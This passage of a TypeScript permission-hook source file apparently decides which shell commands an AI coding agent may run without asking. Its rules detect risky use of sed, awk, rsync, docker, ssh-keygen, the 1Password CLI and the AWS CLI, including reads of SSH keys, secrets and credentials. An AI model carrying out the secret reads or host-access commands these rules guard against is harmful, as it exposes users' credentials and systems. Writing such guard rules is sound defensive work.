    const [sub, device, operation, ...rest] = cmdInfo.args.slice(1)
    if (sub === "list" || sub === "help" || sub === "get_app_container") return allow(`simctl: ${sub}`)
    if (sub !== "io" || operation !== "screenshot" || device === undefined || /\s/.test(device)) return unknown("simctl")
    const files = rest.filter((a) => !/^--(?:type|display|mask)=[\w-]+$/.test(a))
    return files.length === 1 && (files[0] === "-" || !files[0]!.startsWith("-")) ? touches("simctl", files[0]!, "write", ctx) : unknown("simctl")
  },

  devicectl: (cmdInfo, ctx) => {
    const [sub, ...rest] = cmdInfo.args.slice(1)
    if (sub === "help" || (cmdInfo.args.length === 2 && (sub === "--help" || sub === "-h" || sub === "--version"))) return allow("devicectl: help")
    if (sub !== "list" || wordsMayChange(rest, ctx) || rest.some((a) => opaque(a, ctx))) return unknown("devicectl")
    for (let i = 0; i < rest.length; i++) {
      const arg = rest[i]!
      const output = arg.match(/^(?:-j|-l|--json-output|--log-output)(?:=(.*))?$/)
      if (output) {
        const result = touches("devicectl", output[1] ?? rest[++i] ?? "", "write", ctx)
        if (result.decision !== "allow") return result
      } else if (/^-[^-]*[jl]/.test(arg)) return unknown("devicectl")
    }
    return allow("devicectl: list")
  },

  // AXe reads and drives a simulator or a connected iPhone, by the same
  // commands, so those pass only for a device that is a simulator here.
  axe: (cmdInfo, ctx) => {
    const args = cmdInfo.args.slice(1)
    if (args[0] === "--output" && (args[1] === "json" || args[1] === "text")) args.splice(0, 2)
    const [sub, ...rest] = args
    if (sub === undefined) return unknown("axe")
    if (["--help", "-h", "--version", "help"].includes(sub)) return allow("axe: help")
    if (/^[a-z-]+$/.test(sub) && rest.length === 1 && (rest[0] === "--help" || rest[0] === "-h")) return allow("axe: help")
    if (sub === "list-simulators" || sub === "list-devices" || sub === "doctor") return allow(`axe: ${sub}`)
    if (!AXE_SCREEN_COMMANDS.has(sub) || wordsMayChange(rest, ctx) || rest.some((a) => opaque(a, ctx) || a.includes("$(") || /^--(?:agent|file)(?:=|$)/.test(a))) return unknown("axe")
    const devices = rest.flatMap((a, i) => a === "--udid" ? [rest[i + 1] ?? ""] : a.startsWith("--udid=") ? [a.slice("--udid=".length)] : [])
    if (devices.length !== 1 || !(devices[0]!.includes("$") || isSimulator(devices[0]!))) return unknown("axe")
    if (sub !== "screenshot") return allow(`axe: ${sub} on a simulator`)
    const outputs = rest.flatMap((a, i) => a === "--output" ? [rest[i + 1] ?? ""] : a.startsWith("--output=") ? [a.slice("--output=".length)] : [])
    return outputs.length > 1 ? unknown("axe") : touches("axe", outputs[0] ?? "screenshot.png", "write", ctx)
  },

  // The dev-server supervisor. A repository's own `bin/dev` is another
  // program, also when that folder comes first on the hook's PATH.
  dev: (cmdInfo) => {
    const program = cmdInfo.path ?? Bun.which("dev")
    if (program !== null && expandTilde(program) !== expandTilde("~/.local/bin/dev")) return unknown("dev")
    const sub = cmdInfo.args[1] ?? "status"
    return ["status", "logs", "log", "which", "help", "--help"].includes(sub) ? allow(`dev: ${sub}`) : unknown("dev")
  },

  // tmux reads. A word ending in `;` starts another tmux command, and a
  // `#(...)` in a format runs a shell command, so formats may hold only plain
  // `#{name}` fields.
  tmux: (cmdInfo, ctx) => {
    const args = cmdInfo.args.slice(1)
    if (args.length === 1 && args[0] === "-V") return allow("tmux: version")
    const unsafe = wordsMayChange(args, ctx) || args.some((a) => opaque(a, ctx) || /[*?[]|\$\(/.test(a) || a.split(/\s+/).some((w) => w.endsWith(";")) || /#[({]/.test(a.replace(/#\{[a-z_@][\w-]*\}/g, "")))
    if (unsafe) return unknown("tmux")
    while (args[0]?.startsWith("-")) {
      if (!/^-[LS]/.test(args[0]) || /\s/.test(args[0].length === 2 ? args[1] ?? "" : args[0])) return unknown("tmux")
      args.splice(0, args[0].length === 2 ? 2 : 1)
    }
    const [sub, ...rest] = args
    if (sub === undefined || !TMUX_READS.has(sub)) return unknown("tmux")
    if (TMUX_NEEDS_PRINT.has(sub) && (!rest.some((a) => /^-[aeJNqCv]*p/.test(a)) || rest.some((a) => /^-[A-Za-z]*I/.test(a)))) return unknown("tmux")
    return allow(`tmux: ${sub}`)
  },

  PlistBuddy: (cmdInfo, ctx) => {
    const args = cmdInfo.args.slice(1)
    if (wordsMayChange(args, ctx) || args.some((a) => opaque(a, ctx))) return unknown("PlistBuddy")
    const files: string[] = []
    let prints = 0
    for (let i = 0; i < args.length; i++) {
      const arg = args[i]!
      if (arg === "-x") continue
      if (arg === "-c") {
        if (!/^print(?:\s|$)/i.test(args[++i] ?? "")) return unknown("PlistBuddy")
        prints++
      } else if (arg.startsWith("-")) return unknown("PlistBuddy")
      else files.push(arg)
    }
    if (prints === 0 || files.length !== 1) return unknown("PlistBuddy")
    return touches("PlistBuddy", files[0]!, "read", ctx)
  },

  // Makes a new empty file or folder and refuses a path that exists. Its
  // templates, and the `-p`/`--tmpdir` folder, are paths it writes.
  mktemp: (cmdInfo, ctx) => {
    const args = cmdInfo.args.slice(1)
    if (!ctx.scope.tmpdirTrusted || cmdInfo.assigns.length > 0) return unknown("mktemp")   // TMPDIR could be any folder
    if (wordsMayChange(args, ctx) || args.some((a) => /\s/.test(a))) return unknown("mktemp")
    for (let i = 0; i < args.length; i++) {
      const arg = args[i]!
      const folder = arg.match(/^(?:--tmpdir(?:=|$)|-[dqu]*p)(.*)$/)
      const prefix = /^-[dqu]*t$/.test(arg)
      if (prefix && !/^[\w.-]*$/.test(args[++i] ?? "")) return unknown("mktemp")
      if (prefix || /^(?:-[dqu]+|--(?:directory|quiet|dry-run))$/.test(arg)) continue
      if (!folder && arg.startsWith("-")) return unknown("mktemp")
      const dir = folder && (folder[1] || (arg.startsWith("--") ? "" : args[++i] ?? ""))
      if (dir === "") continue   // --tmpdir alone: the usual temp folder
      const result = touches("mktemp", dir ? `${dir.replace(/\/+$/, "")}/tmp.X` : arg, "write", ctx)
      if (result.decision !== "allow") return result
    }
    return allow("mktemp: new temp file")
  },

  // Starting, stopping and deleting the virtual machine stay unknown.
  colima: (cmdInfo) => {
    const reads = new Set(["list", "ls", "status", "version", "help", "--help", "-h"])
    return reads.has(cmdInfo.args[1] ?? "") ? allow("colima: read") : { decision: "pass", reason: "unknown: colima" }
  },

  rsync: (cmdInfo) => {
    const args = cmdInfo.args
    // rsync is cp-equivalent for local copies, UNLESS it deletes destination
    // files, runs a custom transport command, or touches a remote host
    for (let i = 1; i < args.length; i++) {
      const arg = args[i]!
      if (arg === "--delete" || arg === "--del" || arg.startsWith("--delete-")) {
        return prompt("rsync: --delete", `"rsync ${arg}" removes files from the destination`)
      }
      if (arg === "--remove-source-files" || arg === "--remove-sent-files") {
        return prompt("rsync: removes sources", `"rsync ${arg}" deletes source files after transfer`)
      }
      if (arg === "--rsh" || arg.startsWith("--rsh=") || /^-[a-zA-Z0-9]*e/.test(arg)) {
        return prompt("rsync: custom transport", `"rsync -e/--rsh" executes an arbitrary transport command`)
      }
      // Remote path: rsync:// URL, or a colon before the first slash (host: / user@host:)
      if (!arg.startsWith("-") && (arg.startsWith("rsync://") || /^[^/]*:/.test(arg))) {
        return prompt("rsync: remote path", `rsync to/from a remote host ("${arg}") transfers files over the network`)
      }
    }
    return allow("rsync: local copy")
  },

  sed: (cmdInfo, ctx) => {
    // sed only writes with in-place editing. Without it, nothing to check.
    const parsed = parseSedArgs(cmdInfo.args)
    // GNU sed's `e` runs a command, and `w` writes a file, from inside the script.
    for (const script of parsed.scripts) {
      if (/(?:^|[;{}\n]|[\d$/])\s*e(?:\s|$)|s([^\w\s])(?:(?!\1)[^\\]|\\.)*\1(?:(?!\1)[^\\]|\\.)*\1[gpiIm\d]*e/.test(script)) return prompt("sed: e command", "sed's e command runs a shell command")
      for (const m of script.matchAll(/(?:^|[;{}\n]|[\d$/])\s*([wWrR])\s+([^\n;}]+)|\/[gpiIm\d]*w\s+([^\n;}]+)/g)) {
        const decision = checkNamedFiles((m[2] ?? m[3])!.trim(), /[rR]/.test(m[1] ?? "") ? "read" : "write", ctx.config, ctx.scope)
        if (!decision.allowed) return { decision: "prompt", reason: `path-blocked: sed ${decision.reason}`, message: `"sed" targets ${decision.reason}`, hard: true }
      }
    }
    if (!parsed.inPlace) return allow("sed: read-only")

    // "sed -i" does what the Edit tool does, so it gets the same two checks
    // Edit gets in decide.ts: the target path, then the content for secrets.
    // Blanket-prompting instead would be inconsistent with Edit, which
    // auto-approves a write to an unprotected path.
    // A target that is a shell expansion (`sed -i ... $FILE`) renders as a
    // `$NAME` placeholder (parser.ts): it can't be checked against the
    // protected paths, so it counts as undetermined.
    // A protected file among the others is a hard stop all the same.
    for (const file of parsed.files) {
      const decision = checkNamedFiles(file, "write", ctx.config, ctx.scope)
      if (!decision.allowed) {
        return { decision: "prompt", reason: `path-blocked: sed ${decision.reason}`, message: `"sed -i" targets ${decision.reason}`, hard: true }
      }
    }

    const unverifiable = parsed.files.some((f) => f.includes("$"))
    if (parsed.uncertain || unverifiable || parsed.files.length === 0) {
      return prompt("sed: -i with unverifiable target", `"sed -i" edits in place and the target file could not be determined`)
    }

    // No secret scan here: decide.ts already scans the whole Bash command
    // string for credentials before evaluation ever reaches an inspector.
    return allow(`sed: -i on ${parsed.files.length} unprotected file(s)`)
  },

  awk: (cmdInfo, ctx) => {
    // awk is safe UNLESS the script contains system() or getline
    for (const arg of cmdInfo.args) {
      if (arg.startsWith("-")) continue
      if (arg.includes("system(") || arg.includes("system (")) return prompt("awk: system()", "awk script calls system() to execute shell commands")
      for (const m of arg.matchAll(/(>>?|<)\s*"([^"]+)"/g)) {
        const decision = checkNamedFiles(m[2]!, m[1] === "<" ? "read" : "write", ctx.config, ctx.scope)
        if (!decision.allowed) return { decision: "prompt", reason: `path-blocked: awk ${decision.reason}`, message: `"awk" targets ${decision.reason}`, hard: true }
      }
      // Outside strings and patterns, one `|` pipes to a command.
      if (/print/.test(arg) && /(?:^|[^|])\|(?!\|)&?\s*(?:""|[A-Za-z_])/.test(arg.replace(/"(?:[^"\\]|\\.)*"/g, '""').replace(/(^|[~(,;{&|!\s])\/(?:[^/\\\n]|\\.)+\//g, "$1 "))) return prompt("awk: pipe to a command", "awk script pipes its output to a command")
      if (/\|&?\s*getline/.test(arg)) return prompt("awk: getline", "awk script uses getline which can execute commands")
    }
    return allow("awk: safe")
  },

  kill: (cmdInfo, ctx) => {
    const args = cmdInfo.args
    // `kill $(pgrep node)` is `pkill node`; `kill $(cat app.pid)` names its own.
    if (args.some((a) => a.includes("$(...)")) && ctx.pipelineCommands.some((c) => c.name === "pgrep" || c.name === "pidof")) return killByPattern(cmdInfo)
    // kill [-signal] pid...
    let signalSeen = false
    for (let i = 1; i < args.length; i++) {
      const arg = args[i]!
      if (arg === "-s") { i++; signalSeen = true; continue }
      if (arg === "-l" || arg === "--list") continue
      if (!signalSeen && (/^-\d+$/.test(arg) || /^-[A-Z]+$/.test(arg))) {
        signalSeen = true
        continue
      }
      if (arg === "1" || arg === "-1") return prompt("kill: dangerous PID", "Sending signal to PID 1 affects critical system processes")
    }
    return allow("kill: safe")
  },

  // A kill by pattern stops every match, including processes another
  // session started. Listing signals or asking for help kills nothing.
  pkill: (cmdInfo) => killByPattern(cmdInfo),
  killall: (cmdInfo) => killByPattern(cmdInfo),

  "ssh-keygen": (cmdInfo, ctx) => {
    // The key files it writes or reads (-f, the CA key -s, and the files a
    // CA signs) go through the protected paths, as cp's do: ~/.ssh is one.
    // getopt rules: in a cluster like `-lf<path>`, the first option that
    // takes a value takes the rest of the word, or else the next word.
    const takesValue = new Set("abCDEFfGIJjKmMNnOPRrSstVwYZz")
    const args = cmdInfo.args
    const paths: string[] = []
    const options = new Set<string>()
    for (let i = 1; i < args.length; i++) {
      const arg = args[i]!
      if (!arg.startsWith("-") || arg === "-") {
        paths.push(arg)
        continue
      }
      for (let j = 1; j < arg.length; j++) {
        const option = arg[j]!
        options.add(option)
        if (!takesValue.has(option)) continue
        const value = j + 1 < arg.length ? arg.slice(j + 1) : args[++i]
        if ((option === "f" || option === "s") && value !== undefined) paths.push(value)
        break
      }
    }
    // -l prints a fingerprint and -F looks a host up; -R and -H rewrite
    // ~/.ssh/known_hosts when no file is named.
    const reads = (options.has("l") || options.has("F")) && [...options].every((o) => "lFfvE".includes(o))
    if ((options.has("R") || options.has("H")) && !options.has("f")) paths.push("~/.ssh/known_hosts")
    // With nothing named it asks for the file, and an answer from the line takes ~/.ssh.
    if (paths.length === 0 && (cmdInfo.stdinFromPipe || cmdInfo.stdin !== undefined) && [...options].every((o) => "tbCNqaovm".includes(o))) paths.push("~/.ssh/id_ed25519")
    for (const path of paths) {
      if (ctx.strictPlaceholders && path.includes("$")) {
        return { decision: "prompt", reason: `ssh-keygen: key path held in a variable`, message: `"ssh-keygen" key file is held in a variable hall-pass cannot read (${path})`, unreadable: true }
      }
      const decision = checkNamedFiles(path, reads ? "read" : "write", ctx.config, ctx.scope)
      if (!decision.allowed) {
        return { decision: "prompt", reason: `path-blocked: ssh-keygen ${decision.reason}`, message: `"ssh-keygen" targets ${decision.reason}`, hard: true }
      }
    }
    return allow("ssh-keygen: no protected path")
  },

  chmod: (cmdInfo) => {
    const args = cmdInfo.args
    for (let i = 1; i < args.length; i++) {
      const arg = args[i]!
      if (arg.startsWith("-")) continue
      if (/^\d{3,4}$/.test(arg)) {
        const mode = arg.length === 4 ? arg : "0" + arg
        const special = parseInt(mode[0]!)
        const other = parseInt(mode[3]!)
        if (special > 0) return prompt("chmod: setuid/setgid/sticky", "Sets setuid/setgid bit which can escalate privileges")
        if (other >= 6) return prompt("chmod: world-writable", "Makes file world-writable")
      }
      if (/[+]s/.test(arg)) return prompt("chmod: setuid/setgid", "Sets setuid/setgid bit which can escalate privileges")
      if (/[oa][+]w/.test(arg)) return prompt("chmod: world-writable", "Makes file world-writable")
      if (arg === "777" || arg === "666") return prompt("chmod: unsafe mode", `chmod ${arg} makes file world-readable and writable`)
    }
    return allow("chmod: safe")
  },

  "docker-compose": (cmdInfo, ctx) => ctx.evaluate({ ...named(["docker", "compose", ...cmdInfo.args.slice(1)], cmdInfo.assigns, cmdInfo) }),

  docker: (cmdInfo, ctx) => {
    const args = cmdInfo.args
    // A database client in a container changes the same data as one outside it.
    for (const words of commandsInContainer(args)) {
      if (words.length === 1 || !ctx.dbClients.has(words[0]!.split("/").pop()!)) continue
      const judged = ctx.evaluate(named(words, [], cmdInfo))
      if (judged.decision === "prompt") return judged
    }
    if (args.length < 2) return allow("docker: no subcommand")
    const subcmd = args[1]!

    const safeSubcmds = new Set([
      "ps", "images", "logs", "inspect", "stats", "top",
      "version", "info", "network", "volume", "system",
      "build", "pull", "tag", "login", "logout",
      "compose", "container", "image",
    ])
    if (args.slice(1).some((a, i, all) => (a === "prune" || (a === "rm" && all[i - 1] === "volume")))) return prompt("docker: deletes data", "Docker prune and volume rm delete data")
    const starts = args.slice(1, 4).some((a) => a === "run" || a === "exec" || a === "create")
    if (starts && args.some((a, i) => /^--(?:privileged(?:=true)?|cap-add.*|device.*|(?:pid|net|network|userns|ipc|uts)=host|security-opt.*)$/.test(a) || (/^--(?:pid|net|network|userns|ipc|uts)$/.test(args[i - 1] ?? "") && a === "host") || /^(?:--volume=|-v)?(?:\/|\/var\/run\/docker\.sock|\/run\/docker\.sock):/.test(a) || /(?:source|src)=(?:\/|\/var\/run\/docker\.sock)(?:,|$)/.test(a))) return prompt("docker: host access", "Docker gives the container access to the host")
    if (safeSubcmds.has(subcmd)) return allow(`docker: ${subcmd}`)

    if (subcmd === "run" || subcmd === "exec") {
      for (const arg of args) {
        if (arg === "--privileged") return prompt("docker: --privileged", "Docker --privileged gives full host access")
        if (arg === "--pid=host" || arg === "--net=host" || arg === "--network=host") {
          return prompt("docker: host namespace", "Docker with host namespace shares host's process/network space")
        }
        if (arg.startsWith("-v") || arg.startsWith("--volume")) {
          const vol = arg.includes("=") ? arg.split("=")[1] : args[args.indexOf(arg) + 1]
          if (vol && vol.startsWith("/:/")) return prompt("docker: root volume mount", "Docker mounts root filesystem into container")
        }
      }
      return allow(`docker: ${subcmd}`)
    }

    if (subcmd === "stop" || subcmd === "rm" || subcmd === "rmi" || subcmd === "restart") {
      return allow(`docker: ${subcmd}`)
    }

    return prompt(`docker: unknown subcommand ${subcmd}`, `Unknown docker subcommand "${subcmd}"`)
  },

  node: (cmdInfo) => {
    if (hasInlineCode(cmdInfo.args, NODE_INLINE))
      return prompt("node: inline code", "Node -e/--eval runs arbitrary inline code")
    if (runsStdinProgram(cmdInfo, NODE_INLINE))
      return prompt("node: program from stdin", "Node is running a program supplied on standard input")
    return allow("node: script runner")
  },

  python: (cmdInfo) => {
    if (hasInlineCode(cmdInfo.args, PYTHON_INLINE))
      return prompt("python: inline code", "Python -c runs arbitrary inline code")
    if (runsStdinProgram(cmdInfo, PYTHON_INLINE))
      return prompt("python: program from stdin", "Python is running a program supplied on standard input")
    return allow("python: script runner")
  },

  python3: (cmdInfo) => {
    if (hasInlineCode(cmdInfo.args, PYTHON_INLINE))
      return prompt("python3: inline code", "Python -c runs arbitrary inline code")
    if (runsStdinProgram(cmdInfo, PYTHON_INLINE))
      return prompt("python3: program from stdin", "Python is running a program supplied on standard input")
    return allow("python3: script runner")
  },

  // -- Command wrappers (proxy another command) --

  xcrun: (cmdInfo, ctx) => {
    const args = cmdInfo.args
    // xcrun [options] tool [args...]
    for (let i = 1; i < args.length; i++) {
      const arg = args[i]!
      if (arg === "--sdk" || arg === "--toolchain") { i++; continue }
      if (arg === "--find" || arg === "--show-sdk-path" || arg === "--show-sdk-version" ||
          arg === "--show-sdk-platform-path" || arg === "--show-sdk-platform-version") {
        return allow("xcrun: info query")
      }
      if (arg === "-l" || arg === "--log" || arg === "-n" || arg === "--no-cache") continue
      if (arg.startsWith("-")) continue
      // First non-flag arg is the tool to run
      const subArgs = args.slice(i)
      const subCmd: CommandInfo = { name: subArgs[0]!, args: subArgs, assigns: [] }
      return ctx.evaluate(subCmd)
    }
    return allow("xcrun: no tool specified")
  },

  // -- Remote access & scripting --

  ssh: () => {
    return prompt("ssh: remote access", "SSH opens a remote shell session")
  },

  osascript: () => {
    return prompt("osascript: AppleScript execution", "osascript can execute system-level AppleScript commands")
  },

  // -- Commands with safe/unsafe subcommands --

  defaults: (cmdInfo) => {
    const args = cmdInfo.args
    if (args.length < 2) return allow("defaults: no subcommand")
    const subcmd = args[1]!
    const readCmds = new Set(["read", "read-type", "find", "domains", "export"])
    if (readCmds.has(subcmd)) return allow(`defaults: ${subcmd}`)
    return prompt(`defaults: ${subcmd}`, `"defaults ${subcmd}" modifies macOS system preferences`)
  },

  launchctl: (cmdInfo) => {
    const args = cmdInfo.args
    if (args.length < 2) return allow("launchctl: no subcommand")
    const subcmd = args[1]!
    const safeCmds = new Set(["list", "print", "blame", "dumpstate", "dumpjpcategory"])
    if (safeCmds.has(subcmd)) return allow(`launchctl: ${subcmd}`)
    return prompt(`launchctl: ${subcmd}`, `"launchctl ${subcmd}" modifies system services`)
  },

  networksetup: (cmdInfo) => {
    const args = cmdInfo.args
    for (const arg of args) {
      if (arg.startsWith("-set") || arg.startsWith("-create") ||
          arg.startsWith("-remove") || arg.startsWith("-add") ||
          arg === "-ordernetworkservices" || arg === "-switchtodefault") {
        return prompt("networksetup: modifies network config", "networksetup modifies system network configuration")
      }
    }
    return allow("networksetup: read-only query")
  },

  tmutil: (cmdInfo) => {
    const args = cmdInfo.args
    if (args.length < 2) return allow("tmutil: no subcommand")
    const subcmd = args[1]!
    const safeCmds = new Set([
      "version", "status", "destinationinfo", "latestbackup", "listbackups",
      "machinedirectory", "calculatedrift", "compare", "uniquesize",
      "isexcludedpath", "associatedisk",
    ])
    if (safeCmds.has(subcmd)) return allow(`tmutil: ${subcmd}`)
    return prompt(`tmutil: ${subcmd}`, `"tmutil ${subcmd}" modifies Time Machine backups`)
  },

  diskutil: (cmdInfo) => {
    const args = cmdInfo.args
    if (args.length < 2) return allow("diskutil: no subcommand")
    const subcmd = args[1]!
    const safeCmds = new Set([
      "list", "info", "activity", "verifyDisk", "verifyVolume",
    ])
    if (safeCmds.has(subcmd)) return allow(`diskutil: ${subcmd}`)
    // `diskutil apfs` has its own subcommands — only allow read-only ones
    if (subcmd === "apfs") {
      const apfsSub = args[2]
      const apfsSafe = new Set(["list", "listUsers", "listCryptoUsers", "listGroups"])
      if (apfsSub && apfsSafe.has(apfsSub)) return allow(`diskutil apfs: ${apfsSub}`)
      return prompt(`diskutil apfs: ${apfsSub ?? "no subcommand"}`, `"diskutil apfs ${apfsSub ?? ""}" can modify APFS volumes`)
    }
    return prompt(`diskutil: ${subcmd}`, `"diskutil ${subcmd}" can modify or erase disks`)
  },

  security: (cmdInfo) => {
    const args = cmdInfo.args
    if (args.length < 2) return allow("security: no subcommand")
    const subcmd = args[1]!
    // Read-only info queries that don't reveal secrets
    const safeCmds = new Set([
      "list-keychains", "default-keychain", "login-keychain",
      "show-keychain-info", "find-certificate", "verify-cert", "error",
    ])
    if (safeCmds.has(subcmd)) return allow(`security: ${subcmd}`)
    return prompt(`security: ${subcmd}`, `"security ${subcmd}" accesses or modifies Keychain data`)
  },

  // 1Password CLI. A thread may read secrets freely only from the vaults the
  // user lists in `[op] readable_vaults` (global config only), or the exact
  // addresses in `[op] readable_references`. Metadata that returns no secret
  // is allowed; changes to a vault stay a judgment call. Everything else,
  // every read that cannot be proven to land in a listed vault included, is
  // a hard stop: it asks in every mode, and Codex refuses it. A secrets
  // manager fails closed.
  op: (cmdInfo, ctx) => {
    const args = cmdInfo.args
    const { readable_references, readable_vaults } = ctx.config.op
    if (opHelp(args, ctx)) return allow("op: help")

    const reference = opRead(args)
    if (reference !== null && readable_references.includes(reference)) {
      return { decision: "allow", reason: "op read: listed in [op] readable_references", grant: true }
    }
    if (!opElsewhere(cmdInfo) && !opExpands(args)) {
      const vault = reference === null ? null : referenceVault(reference)
      if (vault !== null && vaultListed(vault, readable_vaults)) {
        return { decision: "allow", reason: "op read: vault listed in [op] readable_vaults", grant: true }
      }
      const itemGet = opItemGet(args)
      if (itemGet !== null && vaultListed(itemGet.vault, readable_vaults)) {
        return { decision: "allow", reason: "op item get: vault listed in [op] readable_vaults", grant: true }
      }
    }

    const words = opCommandWords(args)
    const [noun, verb, third] = words ?? []
    if (words !== null) {
      if (noun === undefined || noun === "whoami" || noun === "signout") return allow(`op: ${noun ?? "interactive"}`)
      // `--raw` prints a session token; a variable could be holding it.
      if (noun === "signin" && !args.includes("--raw") && !opExpands(args)) return allow("op: signin")
      if (OP_META_NOUNS.has(noun) && (verb === undefined || verb === "list" || verb === "ls" || verb === "get")) {
        return allow(`op: ${noun} ${verb ?? ""}`.trim())
      }
      if (noun === "item" && (verb === "list" || verb === "ls")) return allow(`op: item ${verb}`)
      if (noun === "item" && verb === "template" && (third === "list" || third === "ls" || third === "get")) {
        return allow(`op: item template ${third}`)
      }
      if (OP_WRITE_NOUNS.has(noun) && verb !== undefined && OP_WRITE_VERBS.has(verb)) {
        const label = `op: ${noun} ${verb}`
        return prompt(label, `"${label}" changes a 1Password vault`)
      }
    }

    // The label names the command as written, for the question and the audit log.
    const [shownNoun, shownVerb] = args.slice(1).filter((a) => !a.startsWith("-"))
    const label = shownNoun === undefined ? "op" : `op: ${shownNoun}${shownVerb && OP_TWO_WORD_NOUNS.has(shownNoun) ? " " + shownVerb : ""}`
    const listed = readable_vaults.length > 0
      ? `Only reads from the vaults in [op] readable_vaults (${readable_vaults.join(", ")}), written out in full with no --account, skip this question.`
      : "No vault is listed in [op] readable_vaults, so every read asks."
    const hint = noun === "item" && verb === "get" && readable_vaults.length > 0 ? ` If the item is in one of them, add --vault ${readable_vaults[0]}.` : ""
    return { decision: "prompt", reason: label, message: `"${label}" can reveal a 1Password secret. ${listed}${hint}`, hard: true }
  },

  // yt-dlp media downloader. Network fetch + file writes are in the same risk
  // class as curl/wget (already safe). Prompt only when flags can execute
  // arbitrary commands or external programs on downloaded content.
  "yt-dlp": (cmdInfo) => {
    const EXEC_FLAGS = new Set([
      "--exec", "--exec-before-download",
      "--external-downloader", "--downloader", "--downloader-args",
    ])
    for (const arg of cmdInfo.args.slice(1)) {
      const flag = arg.split("=")[0]!
      if (EXEC_FLAGS.has(flag)) {
        return prompt(`yt-dlp: ${flag}`, `yt-dlp "${flag}" can execute arbitrary commands or external programs`)
      }
    }
    return allow("yt-dlp: download")
  },

  railway: (cmdInfo, ctx) => {
    const args = cmdInfo.args
    if (args.length < 2) return allow("railway: no subcommand")
    // Skip flags like --json, -e, --environment before the subcommand
    let subcmdIdx = 1
    while (subcmdIdx < args.length) {
      const arg = args[subcmdIdx]!
      if (arg === "-e" || arg === "--environment" || arg === "--service" || arg === "--project") {
        subcmdIdx += 2
        continue
      }
      if (arg === "--json" || arg === "-j") { subcmdIdx++; continue }
      if (arg.startsWith("-")) { subcmdIdx++; continue }
      break
    }
    if (subcmdIdx >= args.length) return allow("railway: flags only")
    const subcmd = args[subcmdIdx]!

    const safeCmds = new Set([
      "whoami", "status", "logs", "version",
      "init", "link", "unlink", "service",
      "variables", "environment", "domain", "volume",
      "login", "logout", "docs", "shell", "open",
      "list",
    ])
    // `railway variables` lists, but also sets and deletes: `--set K=V`,
    // `--set-from-stdin K`, and the `set` and `delete` subcommands it shares
    // with `railway variable`. Only listing is safe.
    if (subcmd === "variables") {
      const rest = args.slice(subcmdIdx + 1)
      for (let i = 0; i < rest.length; i++) {
        const arg = rest[i]!
        if (arg === "-s" || arg === "--service" || arg === "-e" || arg === "--environment") { i++; continue }
        if (/^--set(-from-stdin)?(=|$)/.test(arg)) return prompt("railway: variables --set", `"railway variables ${arg.split("=")[0]}" changes a deployed service's variables`)
        if (arg.startsWith("-")) continue
        if (arg !== "list" && arg !== "help") return prompt(`railway: variables ${arg}`, `"railway variables ${arg}" changes a deployed service's variables`)
        break
      }
      return allow("railway: variables")
    }
    const removes = ["environment", "volume", "domain", "service"].includes(subcmd) && args.slice(subcmdIdx + 1).find((a) => /^(?:delete|remove|rm)$/.test(a))
    if (removes) return prompt(`railway: ${subcmd} ${removes}`, `"railway ${subcmd} ${removes}" deletes part of a deployment`)
    if (safeCmds.has(subcmd)) return allow(`railway: ${subcmd}`)

    // `railway run` proxies another command — evaluate the inner command
    if (subcmd === "run") {
      const innerArgs = args.slice(subcmdIdx + 1)
      if (innerArgs.length === 0) return prompt("railway run: no command", "railway run with no command")
      const subCmd: CommandInfo = { name: innerArgs[0]!, args: innerArgs, assigns: [] }
      return ctx.evaluate(subCmd)
    }

    return prompt(`railway: ${subcmd}`, `"railway ${subcmd}" may modify deployment state`)
  },

  aws: (cmdInfo) => {
    const args = cmdInfo.args
    // aws [global-options] <service> <verb> [params]
    // Walk past leading global options to find the service token.
    let i = 1
    while (i < args.length) {
      const arg = args[i]!
      if (arg === "--version") return allow("aws: version")
      if (arg === "--help" || arg === "-h" || arg === "help") return allow("aws: help")
      // Boolean global flags
      if (arg === "--debug" || arg === "--no-paginate" || arg === "--no-cli-pager" ||
          arg === "--no-sign-request" || arg === "--no-verify-ssl" ||
          arg === "--cli-auto-prompt" || arg === "--no-cli-auto-prompt") {
        i++; continue
      }
      // Global flags with attached value (--foo=bar)
      if (arg.startsWith("--profile=") || arg.startsWith("--region=") ||
          arg.startsWith("--output=") || arg.startsWith("--query=") ||
          arg.startsWith("--endpoint-url=") || arg.startsWith("--ca-bundle=") ||
          arg.startsWith("--cli-read-timeout=") || arg.startsWith("--cli-connect-timeout=") ||
          arg.startsWith("--color=")) {
        i++; continue
      }
      // Global flags taking the next arg as value
      if (arg === "--profile" || arg === "--region" || arg === "--output" ||
          arg === "--query" || arg === "--endpoint-url" || arg === "--ca-bundle" ||
          arg === "--cli-read-timeout" || arg === "--cli-connect-timeout" ||
          arg === "--color") {
        i += 2; continue
      }
      if (arg.startsWith("-")) { i++; continue }
      break
    }
    if (i >= args.length) return allow("aws: no service")
    const service = args[i]!.toLowerCase()
    const verb = args[i + 1]?.toLowerCase()
    if (!verb || verb === "help" || verb === "--help") return allow(`aws ${service}: help/no verb`)

    // s3 has its own command verbs (not the standard service API verbs)
    if (service === "s3") {
      if (verb === "ls" || verb === "presign") return allow(`aws s3: ${verb}`)
      return prompt(`aws s3: ${verb}`, `"aws s3 ${verb}" can modify or remove S3 objects`)
    }

    // Reads that print a stored secret or a credential.
    if (/^(?:get-secret-value|batch-get-secret-value|get-login-password|get-authorization-token)$/.test(verb) || (verb.startsWith("get-parameter") && args.includes("--with-decryption"))) {
      return prompt(`aws ${service}: ${verb}`, `"aws ${service} ${verb}" prints a secret`)
    }

    // sts: only allow info verbs; assume-role* and federation issue credentials
    if (service === "sts") {
      const safeSts = new Set([
        "get-caller-identity", "get-session-token",
        "get-access-key-info", "decode-authorization-message",
      ])
      if (safeSts.has(verb)) return allow(`aws sts: ${verb}`)
      return prompt(`aws sts: ${verb}`, `"aws sts ${verb}" can issue or assume credentials`)
    }

    // configure: list/get are read-only; set/import/sso modify config
    if (service === "configure") {
      const safeConfigure = new Set(["list", "list-profiles", "get"])
      // The same key `cat ~/.aws/credentials` stops for.
      if (verb === "get" && /secret_access_key|session_token/.test(args[i + 2] ?? "")) return { ...prompt("aws configure: get a secret", `"aws configure get ${args[i + 2]}" prints a secret`), hard: true } as EvalResult
      if (safeConfigure.has(verb)) return allow(`aws configure: ${verb}`)
      return prompt(`aws configure: ${verb}`, `"aws configure ${verb}" modifies AWS CLI config`)
    }

    // sso: login/logout open browsers and rewrite credentials
    if (service === "sso") {
      const safeSso = new Set(["list-accounts", "list-account-roles", "get-role-credentials"])
      if (safeSso.has(verb)) return allow(`aws sso: ${verb}`)
      return prompt(`aws sso: ${verb}`, `"aws sso ${verb}" affects SSO session state`)
    }

